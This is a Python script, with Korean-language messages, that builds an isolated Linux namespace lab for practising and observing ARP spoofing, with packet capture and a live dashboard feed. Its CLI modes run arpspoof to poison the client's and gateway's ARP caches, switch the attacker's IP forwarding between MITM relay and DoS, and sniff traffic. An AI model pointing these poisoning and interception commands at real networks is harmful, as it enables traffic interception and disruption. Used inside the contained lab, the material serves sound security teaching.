"""Create a standalone, isolated IPv4 lab on Linux."""

import argparse
import json
import os
from pathlib import Path
import queue
import re
import shutil
import signal
import subprocess
import sys
import threading
import time

from practice.packets import ARP_FIELDS, ArpEvidence, decode


DEFAULT_PREFIX = "wfsat"
PREFIX_RE = re.compile(r"^[A-Za-z0-9_-]{1,32}$")
MAC_RE = re.compile(r"([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})")
CLIENT_IP = "192.0.2.2"
ATTACKER_IP = "192.0.2.3"
CLIENT_GATEWAY = "192.0.2.1"
CLIENT_SUBNET = "192.0.2.0/24"
SERVER_IP = "198.51.100.2"
SERVER_GATEWAY = "198.51.100.1"
SERVER_SUBNET = "198.51.100.0/24"
ARP_BPF_FILTER = "arp or icmp"


def now_ms():
    return int(time.time() * 1000)


def parse_neighbors(output):
    entries = []
    for line in output.splitlines():
        parts = line.split()
        if not parts:
            continue
        ip = parts[0]
        mac = ""
        if "lladdr" in parts:
            idx = parts.index("lladdr")
            if idx + 1 < len(parts):
                mac = parts[idx + 1].lower()
        state = parts[-1] if len(parts) >= 2 else ""
        entries.append({"ip": ip, "mac": mac, "state": state})
    return entries


def run(*args):
    # Let each configuration command finish even if the terminal sends Ctrl+C.
    try:
        result = subprocess.run(
            args, check=True, capture_output=True, text=True,
            timeout=10, start_new_session=True,
        )
    except subprocess.CalledProcessError as exc:
        detail = exc.stderr.strip() or f"종료 코드 {exc.returncode}"
        raise RuntimeError(f"{' '.join(args)}: {detail}") from exc
    return result.stdout


def existing_namespaces():
    output = run("ip", "netns", "list")
    return {line.split()[0] for line in output.splitlines() if line.strip()}


class ArpNetwork:
    def __init__(self, prefix=DEFAULT_PREFIX):
        if not PREFIX_RE.fullmatch(prefix):
            raise ValueError("접두사는 영문·숫자·'-'·'_'만 사용해 1~32자로 지정하세요.")
        self.prefix = prefix
        self.client = f"{prefix}-client"
        self.attacker = f"{prefix}-attacker"
        self.gateway = f"{prefix}-gateway"
        self.server = f"{prefix}-server"
        self.roles = {
            "client": self.client,
            "attacker": self.attacker,
            "gateway": self.gateway,
            "server": self.server,
        }
        self.created = []

    @property
    def names(self):
        return (self.client, self.attacker, self.gateway, self.server)

    @property
    def prefix_arg(self):
        return "" if self.prefix == DEFAULT_PREFIX else f" --prefix {self.prefix}"

    def create(self):
        existing = existing_namespaces()
        conflicts = [name for name in self.names if name in existing]
        if conflicts:
            raise RuntimeError(
                f"이미 존재하는 네임스페이스가 있습니다: {', '.join(conflicts)}\n"
                "실행 중인 실습망이 없다면 "
                f"'sudo python3 -m practice.arp_network{self.prefix_arg} --cleanup'"
                "으로 정리 후 다시 실행하세요."
            )

        for name in self.names:
            run("ip", "netns", "add", name)
            self.created.append(name)
            run("ip", "-n", name, "link", "set", "lo", "up")

        # Bridge client and attacker onto one shared L2 segment inside the gateway netns.
        run("ip", "-n", self.gateway, "link", "add", "br-lan", "type", "bridge", "stp_state", "0")

        # Both ends are created inside the lab; neither is attached to the uplink.
        run("ip", "link", "add", "client0", "netns", self.client,
            "type", "veth", "peer", "name", "cl-br", "netns", self.gateway)
        run("ip", "link", "add", "atk0", "netns", self.attacker,
            "type", "veth", "peer", "name", "atk-br", "netns", self.gateway)
        run("ip", "link", "add", "server0", "netns", self.server,
            "type", "veth", "peer", "name", "server-lan0", "netns", self.gateway)

        for port in ("cl-br", "atk-br"):
            run("ip", "-n", self.gateway, "link", "set", port, "master", "br-lan")
            run("ip", "-n", self.gateway, "link", "set", port, "up")

        for namespace, interface, address in (
            (self.client, "client0", CLIENT_IP),
            (self.attacker, "atk0", ATTACKER_IP),
            (self.gateway, "br-lan", CLIENT_GATEWAY),
            (self.gateway, "server-lan0", SERVER_GATEWAY),
            (self.server, "server0", SERVER_IP),
        ):
            run("ip", "-n", namespace, "-4", "addr", "add", f"{address}/24", "dev", interface)
            run("ip", "-n", namespace, "link", "set", interface, "up")

        run("ip", "-n", self.client, "-4", "route", "add", SERVER_SUBNET,
            "via", CLIENT_GATEWAY, "dev", "client0")
        run("ip", "-n", self.attacker, "-4", "route", "add", SERVER_SUBNET,
            "via", CLIENT_GATEWAY, "dev", "atk0")
        run("ip", "-n", self.server, "-4", "route", "add", CLIENT_SUBNET,
            "via", SERVER_GATEWAY, "dev", "server0")
        run("ip", "netns", "exec", self.gateway, "sysctl", "-q", "-w", "net.ipv4.ip_forward=1")
        # Prevent one-arm MITM forwarding on atk0 from emitting spurious ICMP Redirects.
        run("ip", "netns", "exec", self.attacker, "sysctl", "-q", "-w",
            "net.ipv4.conf.all.send_redirects=0")
        run("ip", "netns", "exec", self.attacker, "sysctl", "-q", "-w",
            "net.ipv4.conf.atk0.send_redirects=0")

    def close(self):
        errors = []
        for name in reversed(self.created.copy()):
            try:
                run("ip", "netns", "delete", name)
            except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
                errors.append(f"{name} 정리 실패: {exc}")
            else:
                self.created.remove(name)
        return errors

    def cleanup_existing(self):
        existing = existing_namespaces()
        removed = []
        errors = []
        for name in reversed(self.names):
            if name not in existing:
                continue
            try:
                run("ip", "netns", "delete", name)
            except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
                errors.append(f"{name} 정리 실패: {exc}")
            else:
                removed.append(name)
        return removed, errors

    def device_info(self):
        devices = {}
        for role, ns, iface, ip in (
            ("client", self.client, "client0", CLIENT_IP),
            ("attacker", self.attacker, "atk0", ATTACKER_IP),
            ("gateway", self.gateway, "br-lan", CLIENT_GATEWAY),
            ("server", self.server, "server0", SERVER_IP),
        ):
            line = run("ip", "-n", ns, "-br", "link", "show", "dev", iface).strip()
            match = MAC_RE.search(line)
            devices[role] = {
                "role": role,
                "ns": ns,
                "iface": iface,
                "ip": ip,
                "mac": match.group(1).lower() if match else "",
            }
        return devices

    def neighbor_snapshot(self):
        client_out = run("ip", "-n", self.client, "-4", "neigh", "show", "dev", "client0")
        gw_out = run("ip", "-n", self.gateway, "-4", "neigh", "show", "dev", "br-lan")
        return {
            "client": parse_neighbors(client_out),
            "gateway": parse_neighbors(gw_out),
        }

    def capture_targets(self):
        return (
            ("client", self.client, "client0"),
            ("gateway", self.gateway, "br-lan"),
            ("attacker", self.attacker, "atk0"),
        )


def _stop_proc(proc):
    if proc is None or proc.poll() is not None:
        return
    try:
        os.killpg(proc.pid, signal.SIGTERM)
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        try:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait(timeout=2)
        except OSError:
            pass
    except ProcessLookupError:
        pass


class ArpCliMonitor:
    """Optional background ping + tshark capture + live JSON sync for CLI runs."""

    def __init__(self, network, *, enable_ping=True, enable_capture=True):
        self.network = network
        self.enable_ping = enable_ping
        self.enable_capture = enable_capture
        self.log_root = Path(os.environ.get("WFSAT_LOG_DIR", "/tmp/et_logs"))
        self.live_path = self.log_root / "scenarios" / "arp-spoofing" / "arp_live.json"
        self.session_id = f"cli_arp_{int(time.time())}"
        self.output = self.log_root / "practice" / self.session_id
        self.evidence = ArpEvidence(started=now_ms())
        self.packet_queue = queue.Queue(maxsize=8000)
        self.processes = []
        self.readers = []
        self.capture_started = {}
        self.warnings = []
        self.files = []

    def _read_stream(self, proc, source, filename):
        try:
            for line in iter(proc.stdout.readline, b""):
                pkt = decode(ARP_FIELDS, line.decode("utf-8", "replace"), source, filename)
                if pkt:
                    try:
                        self.packet_queue.put_nowait(pkt)
                    except queue.Full:
                        pass
        finally:
            try:
                proc.stdout.close()
            except OSError:
                pass

    def start(self):
        self.evidence.devices = self.network.device_info()
        self.live_path.parent.mkdir(parents=True, exist_ok=True)
        (self.output / "private").mkdir(parents=True, exist_ok=True)

        if self.enable_capture:
            if shutil.which("tshark"):
                for source, ns, iface in self.network.capture_targets():
                    filename = f"{source}.pcapng"
                    pcap = self.output / "private" / filename
                    argv = [
                        "ip", "netns", "exec", ns, "tshark", "-n", "-l",
                        "-i", iface, "-f", ARP_BPF_FILTER, "-w", str(pcap),
                        "-P", "-T", "fields", "-E", "separator=/t", "-E", "occurrence=f",
                    ]
                    for field in ARP_FIELDS:
                        argv.extend(["-e", field])
                    log_fh = (self.output / "private" / f"capture-{source}.log").open("ab")
                    try:
                        proc = subprocess.Popen(
                            argv, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                            stderr=log_fh, start_new_session=True,
                        )
                    finally:
                        log_fh.close()
                    self.processes.append(proc)
                    self.capture_started[source] = now_ms()
                    self.files.append(filename)
                    reader = threading.Thread(target=self._read_stream, args=(proc, source, filename), daemon=True)
                    self.readers.append(reader)
                    reader.start()
            else:
                self.warnings.append("tshark를 찾을 수 없어 패킷 캡처 없이 ARP 테이블만 연동합니다.")

        if self.enable_ping:
            if shutil.which("ping"):
                proc = subprocess.Popen(
                    ["ip", "netns", "exec", self.network.client, "ping", "-i", "2", "-W", "1", SERVER_IP],
                    stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    start_new_session=True,
                )
                self.processes.append(proc)
            else:
                self.warnings.append("ping 명령을 찾을 수 없어 자동 테스트 트래픽을 시작하지 못했습니다.")

        self.tick()

    def drain_packets(self):
        while True:
            try:
                pkt = self.packet_queue.get_nowait()
            except queue.Empty:
                break
            self.evidence.ingest(pkt)

    def tick(self):
        self.drain_packets()
        try:
            self.evidence.update_neighbors(self.network.neighbor_snapshot(), timestamp=now_ms())
        except (OSError, RuntimeError, subprocess.SubprocessError):
            pass
        self.publish(status="running", active=True, cleanup_complete=False)

    def publish(self, *, status, active, cleanup_complete, errors=()):
        snap = self.evidence.snapshot()
        now = now_ms()
        capture_meta = {
            source: {
                "started": started,
                "status": "stopped" if not active else (
                    "receiving" if now - snap["sources"].get(source, {}).get("last", 0) < 10000 else "no-recent-packets"
                ),
                "count": snap["sources"].get(source, {}).get("count", 0),
            }
            for source, started in self.capture_started.items()
        }
        payload = {
            "id": self.session_id,
            "scenario": "arp-spoofing",
            "source": "cli",
            "status": status,
            "active": active,
            "cleanup_complete": cleanup_complete,
            "pid": os.getpid(),
            "started": self.evidence.started,
            "updated": now,
            "attack_status": "running" if (snap["client_poisoned"] or snap["gateway_poisoned"] or snap["ttl_dropped"]) else "idle",
            "roles": list(self.evidence.devices.values()),
            "capture": capture_meta,
            "files": self.files,
            "errors": list(errors),
            "warnings": list(self.warnings),
            "evidence": snap,
        }
        tmp = self.live_path.with_suffix(".json.tmp")
        try:
            tmp.write_text(json.dumps(payload, ensure_ascii=False), encoding="utf-8")
            tmp.chmod(0o644)
            tmp.replace(self.live_path)
        except OSError:
            pass

    def stop_processes(self):
        for proc in self.processes:
            _stop_proc(proc)
        self.processes.clear()
        for reader in self.readers:
            reader.join(timeout=2)
        self.drain_packets()

    def finalize(self, errors=()):
        self.publish(
            status="failed" if errors else "finished",
            active=False,
            cleanup_complete=not errors,
            errors=errors,
        )


def run_attack(network):
    if network.attacker not in existing_namespaces():
        print(
            f"공격자 네임스페이스({network.attacker})가 없습니다.\n"
            f"먼저 다른 터미널에서 'sudo python3 -m practice.arp_network{network.prefix_arg}'를 실행하세요.",
            file=sys.stderr,
        )
        return 1
    script = Path(__file__).resolve().parents[1] / "arp_spoofing" / "et_arp_spoof.sh"
    if not script.is_file():
        print(f"공격 스크립트를 찾을 수 없습니다: {script}", file=sys.stderr)
        return 1
    env = dict(
        os.environ,
        ARP_IFACE=os.environ.get("ARP_IFACE") or "atk0",
        ARP_GATEWAY=os.environ.get("ARP_GATEWAY") or CLIENT_GATEWAY,
        ARP_TARGET=os.environ.get("ARP_TARGET") or CLIENT_IP,
    )
    os.execvpe("ip", ["ip", "netns", "exec", network.attacker, "bash", str(script)], env)


def show_status(network):
    existing = existing_namespaces()
    missing = [name for name in network.names if name not in existing]
    if missing:
        print(
            f"실습망 네임스페이스가 없습니다: {', '.join(missing)}\n"
            f"먼저 다른 터미널에서 'sudo python3 -m practice.arp_network{network.prefix_arg}'를 실행하세요.",
            file=sys.stderr,
        )
        return 1
    print("[인터페이스 MAC]")
    for label, ns, iface in (
        ("단말      ", network.client, "client0"),
        ("공격자    ", network.attacker, "atk0"),
        ("게이트웨이", network.gateway, "br-lan"),
    ):
        line = run("ip", "-n", ns, "-br", "link", "show", "dev", iface).strip()
        print(f"  {label}  {line}")
    print("\n[단말 ARP 캐시 (client0)]")
    client_arp = run("ip", "-n", network.client, "-4", "neigh", "show", "dev", "client0").strip()
    for line in (client_arp.splitlines() or ["(비어 있음)"]):
        print(f"  {line}")
    print("\n[게이트웨이 ARP 캐시 (br-lan)]")
    gw_arp = run("ip", "-n", network.gateway, "-4", "neigh", "show", "dev", "br-lan").strip()
    for line in (gw_arp.splitlines() or ["(비어 있음)"]):
        print(f"  {line}")
    return 0


def open_shell(network, role):
    target = network.roles[role]
    if target not in existing_namespaces():
        print(
            f"네임스페이스({target})가 없습니다.\n"
            f"먼저 다른 터미널에서 'sudo python3 -m practice.arp_network{network.prefix_arg}'를 실행하세요.",
            file=sys.stderr,
        )
        return 1
    shell = os.environ.get("SHELL") or shutil.which("bash") or "/bin/sh"
    os.execvp("ip", ["ip", "netns", "exec", target, shell])


def _require_ns(network, *roles):
    existing = existing_namespaces()
    missing = [network.roles[r] for r in roles if network.roles[r] not in existing]
    if missing:
        print(
            f"실습망 네임스페이스가 없습니다: {', '.join(missing)}\n"
            f"먼저 다른 터미널에서 'sudo python3 -m practice.arp_network{network.prefix_arg}'를 실행하세요.",
            file=sys.stderr,
        )
        return False
    return True


def run_ping(network, count):
    if not _require_ns(network, "client"):
        return 1
    if not shutil.which("ping"):
        print("필수 명령을 찾을 수 없습니다: ping", file=sys.stderr)
        return 1
    n = max(1, int(count))
    os.execvp("ip", ["ip", "netns", "exec", network.client, "ping", "-c", str(n), "-W", "1", SERVER_IP])


def run_scan(network):
    if not _require_ns(network, "attacker"):
        return 1
    if not shutil.which("ping"):
        print("필수 명령을 찾을 수 없습니다: ping", file=sys.stderr)
        return 1
    print(f"[*] 공격자({network.attacker})에서 LAN 대상 ARP 탐색 중…")
    for target in (CLIENT_GATEWAY, CLIENT_IP):
        subprocess.run(
            ["ip", "netns", "exec", network.attacker, "ping", "-c", "1", "-W", "1", target],
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=5,
        )
    print("\n[공격자가 수집한 LAN ARP 캐시 (atk0)]")
    out = run("ip", "-n", network.attacker, "-4", "neigh", "show", "dev", "atk0").strip()
    for line in (out.splitlines() or ["(수집된 항목 없음)"]):
        print(f"  {line}")
    return 0


def run_forward(network, state):
    if not _require_ns(network, "attacker"):
        return 1
    if state == "status":
        val = run("ip", "netns", "exec", network.attacker, "sysctl", "-n", "net.ipv4.ip_forward").strip()
        mode_desc = "MITM 중계 허용" if val == "1" else "포워딩 꺼짐 (스푸핑 시 패킷 드롭·DoS)"
        print(f"{network.attacker} net.ipv4.ip_forward = {val} ({mode_desc})")
        return 0
    val = "1" if state == "on" else "0"
    run("ip", "netns", "exec", network.attacker, "sysctl", "-q", "-w", f"net.ipv4.ip_forward={val}")
    mode_desc = "MITM 중계 켜짐 (단말 통신 유지 + TTL 1 감소)" if val == "1" else "포워딩 꺼짐 (스푸핑 시 단말 통신 단절·DoS)"
    print(f"[+] {network.attacker} net.ipv4.ip_forward = {val} — {mode_desc}")
    return 0


def run_poison(network, direction):
    if not _require_ns(network, "attacker"):
        return 1
    if not shutil.which("arpspoof"):
        print("필수 명령을 찾을 수 없습니다: arpspoof (sudo apt install -y dsniff)", file=sys.stderr)
        return 1
    fwd = run("ip", "netns", "exec", network.attacker, "sysctl", "-n", "net.ipv4.ip_forward").strip()
    fwd_note = "1 (MITM 중계 중)" if fwd == "1" else "0 (포워딩 꺼짐 → 단말 통신 단절/DoS 상태. --forward on 으로 중계 전환 가능)"
    print(f"[*] ARP 위조 주입 시작 (대상: {direction})")
    print(f"    ip_forward : {fwd_note}")
    print("    종료하려면 Ctrl+C (정상 ARP 재전송으로 캐시 복구)")

    cmds = []
    if direction in ("client", "both"):
        cmds.append(["ip", "netns", "exec", network.attacker, "arpspoof", "-i", "atk0", "-t", CLIENT_IP, CLIENT_GATEWAY])
    if direction in ("gateway", "both"):
        cmds.append(["ip", "netns", "exec", network.attacker, "arpspoof", "-i", "atk0", "-t", CLIENT_GATEWAY, CLIENT_IP])

    stopping = False

    def request_stop(*_):
        nonlocal stopping
        stopping = True

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sig, request_stop)

    procs = []
    try:
        for cmd in cmds:
            procs.append(subprocess.Popen(cmd, stdin=subprocess.DEVNULL, start_new_session=True))
        while not stopping and all(p.poll() is None for p in procs):
            time.sleep(0.25)
    finally:
        print("\n[*] ARP 위조 중단 중… (정상 ARP 재전송 복구)")
        for p in procs:
            _stop_proc(p)
        print("[+] ARP 위조 종료 완료.")
    return 0


def run_sniff(network, count):
    if not _require_ns(network, "attacker"):
        return 1
    if not shutil.which("tcpdump"):
        print("필수 명령을 찾을 수 없습니다: tcpdump", file=sys.stderr)
        return 1
    argv = ["ip", "netns", "exec", network.attacker, "tcpdump", "-ni", "atk0"]
    if count and int(count) > 0:
        argv.extend(["-c", str(int(count))])
    argv.extend(["arp", "or", "icmp"])
    os.execvp("ip", argv)


def main():
    parser = argparse.ArgumentParser(description="Kali VM 내부에 격리된 IPv4 실습망을 준비합니다.")
    parser.add_argument(
        "--prefix",
        default=DEFAULT_PREFIX,
        help=f"네임스페이스 접두사 (기본값: {DEFAULT_PREFIX})",
    )
    parser.add_argument("--no-ping", action="store_true", help="2초 주기 client→server 자동 ping 끄기")
    parser.add_argument("--no-capture", action="store_true", help="대시보드 연동용 tshark 패킷 캡처 끄기")
    mode = parser.add_mutually_exclusive_group()
    mode.add_argument("--attack", action="store_true", help="공격자 네임스페이스에서 et_arp_spoof.sh 일괄 실행")
    mode.add_argument("--ping", nargs="?", const=3, type=int, metavar="N", help="단말에서 서버로 N회 ping (기본 3회)")
    mode.add_argument("--scan", action="store_true", help="공격자에서 LAN 대상(게이트웨이·단말) ARP 탐색")
    mode.add_argument(
        "--poison",
        nargs="?",
        const="both",
        choices=("both", "client", "gateway"),
        help="ip_forward 변경 없이 순수 위조 ARP만 주입 (both|client|gateway)",
    )
    mode.add_argument(
        "--forward",
        choices=("on", "off", "status"),
        help="공격자 ip_forward 수동 전환/조회 (off=통신단절 DoS, on=MITM 중계)",
    )
    mode.add_argument("--sniff", nargs="?", const=10, type=int, metavar="N", help="공격자(atk0)에서 ARP/ICMP 패킷 N개 감청 (0=무제한)")
    mode.add_argument("--status", action="store_true", help="단말·공격자·게이트웨이 MAC과 ARP 캐시 출력")
    mode.add_argument(
        "--shell",
        choices=("client", "attacker", "gateway", "server"),
        help="지정한 역할의 네임스페이스 셸 진입",
    )
    mode.add_argument("--cleanup", action="store_true", help="남아 있는 실습망 네임스페이스 정리")
    args = parser.parse_args()

    if sys.platform != "linux" or os.geteuid() != 0:
        parser.exit(1, "Linux에서 root 권한으로 실행하세요.\n")
    for binary in ("ip", "sysctl"):
        if not shutil.which(binary):
            parser.exit(1, f"필수 명령을 찾을 수 없습니다: {binary}\n")

    try:
        network = ArpNetwork(prefix=args.prefix)
    except ValueError as exc:
        parser.exit(2, f"{exc}\n")

    if (
        args.cleanup or args.attack or args.status or args.shell
        or args.ping is not None or args.scan or args.poison is not None
        or args.forward is not None or args.sniff is not None
    ):
        try:
            if args.cleanup:
                removed, errors = network.cleanup_existing()
                for error in errors:
                    print(error, file=sys.stderr)
                if errors:
                    return 1
                if removed:
                    print(f"실습망 정리 완료 ({', '.join(removed)})")
                else:
                    print("정리할 네임스페이스가 없습니다.")
                return 0
            if args.attack:
                return run_attack(network)
            if args.ping is not None:
                return run_ping(network, args.ping)
            if args.scan:
                return run_scan(network)
            if args.poison is not None:
                return run_poison(network, args.poison)
            if args.forward is not None:
                return run_forward(network, args.forward)
            if args.sniff is not None:
                return run_sniff(network, args.sniff)
            if args.status:
                return show_status(network)
            return open_shell(network, args.shell)
        except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
            print(exc, file=sys.stderr)
            return 1

    stopping = False

    def request_stop(*_):
        nonlocal stopping
        stopping = True

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sig, request_stop)

    errors = []
    monitor = None
    try:
        network.create()
        monitor = ArpCliMonitor(
            network,
            enable_ping=not args.no_ping,
            enable_capture=not args.no_capture,
        )
        monitor.start()
        if not stopping:
            print(
                "격리 실습망 준비 완료 (대시보드 실시간 연동 활성)\n"
                f"  단말       {network.client}  client0 {CLIENT_IP}/24\n"
                f"  공격자     {network.attacker}  atk0 {ATTACKER_IP}/24\n"
                f"  게이트웨이 {network.gateway}  br-lan {CLIENT_GATEWAY}/24 (cl-br, atk-br)"
                f"  server-lan0 {SERVER_GATEWAY}/24\n"
                f"  서버       {network.server}  server0 {SERVER_IP}/24\n"
                "\n빠른 실행 (2줄):\n"
                f"  공격 일괄  sudo python3 -m practice.arp_network{network.prefix_arg} --attack\n"
                "\n단계별 실습 옵션:\n"
                f"  정상 통신  sudo python3 -m practice.arp_network{network.prefix_arg} --ping 3\n"
                f"  LAN 탐색   sudo python3 -m practice.arp_network{network.prefix_arg} --scan\n"
                f"  ARP 위조   sudo python3 -m practice.arp_network{network.prefix_arg} --poison both\n"
                f"  포워딩     sudo python3 -m practice.arp_network{network.prefix_arg} --forward on\n"
                f"  패킷 감청  sudo python3 -m practice.arp_network{network.prefix_arg} --sniff 10\n"
                f"  상태 확인  sudo python3 -m practice.arp_network{network.prefix_arg} --status\n"
                "이 터미널에서 Ctrl+C를 누르면 실습망을 정리합니다.",
                flush=True,
            )
        last_tick = time.monotonic()
        while not stopping:
            time.sleep(0.25)
            now_mono = time.monotonic()
            if now_mono - last_tick >= 1.0:
                last_tick = now_mono
                monitor.tick()
    except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
        errors.append(str(exc))
    finally:
        if monitor is not None:
            monitor.stop_processes()
        errors.extend(network.close())
        if monitor is not None:
            monitor.finalize(errors=errors)

    for error in errors:
        print(error, file=sys.stderr)
    if errors:
        return 1
    print("실습망 정리 완료")
    return 0


if __name__ == "__main__":
    sys.exit(main())
